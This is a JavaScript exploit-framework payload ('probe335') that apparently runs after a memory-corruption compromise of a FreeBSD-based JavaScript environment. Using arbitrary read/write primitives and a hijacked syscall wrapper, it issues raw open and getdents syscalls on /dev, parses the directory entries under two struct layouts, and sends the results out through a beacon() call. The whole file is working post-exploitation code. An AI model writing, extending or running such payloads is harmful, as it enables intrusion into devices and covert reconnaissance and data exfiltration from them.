// probe335 — read /dev direntries and dump raw bytes, parsing both FreeBSD
// layouts: A = {fileno u64@0, reclen u16@8, type u8@10, namlen u16@11, off u64@16, name@24}
//            B = {fileno u64@0, off u64@8, reclen u16@16, type u8@18, namlen u16@19, name@21}
globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;
let P = 0, buf = 0, basep = 0, fd = -1, got = -2;
function poc_prepare() {
  const s = '/dev'; P = malloc(16);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i));
  write8(P + s.length, 0);
  buf = malloc(0x2000); basep = malloc(8);
  for (let i = 0; i < 8; i++) write8(basep + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 0], tag: 'open_dev' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  return [{ rax: 196, address: t.syscall_wrapper, args: [fd, buf, 0x2000, basep], tag: 'getdents' }, { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { if (v[1] !== null) fd = Number(BigInt.asIntN(64, v[1])); return false; }
  if (v[1] !== null) got = Number(BigInt.asIntN(64, v[1]));
  return true;
}
function parse(hdr, reclenOff, namlenOff, maxOff) {
  const names = [];
  try {
    let off = 0;
    while (off + hdr <= got) {
      const b = read_memory(buf + off, hdr, 'd');
      const reclen = b[reclenOff] | (b[reclenOff + 1] << 8);
      const namlen = b[namlenOff] | (b[namlenOff + 1] << 8);
      if (reclen < hdr || off + reclen > got) break;
      if (namlen > 0 && namlen < 128) {
        const nb = read_memory(buf + off + hdr, namlen, 'n');
        let s = '';
        for (let i = 0; i < namlen; i++) s += String.fromCharCode(nb[i]);
        names.push(s);
      }
      off += reclen;
    }
  } catch (x) { names.push('ERR'); }
  return names.slice(0, maxOff).join(',');
}
function poc_finish() {
  let hex = '';
  try {
    const b = read_memory(buf, 64, 'h');
    for (let i = 0; i < b.length; i++) hex += (b[i] < 16 ? '0' : '') + b[i].toString(16);
  } catch (x) { hex = 'ERR'; }
  const a = parse(24, 8, 11, 40);
  const bb = parse(21, 16, 19, 40);
  beacon('P335', `got=${got}|hex=${hex}|A=${a}|B=${bb}`.slice(0, 900));
}
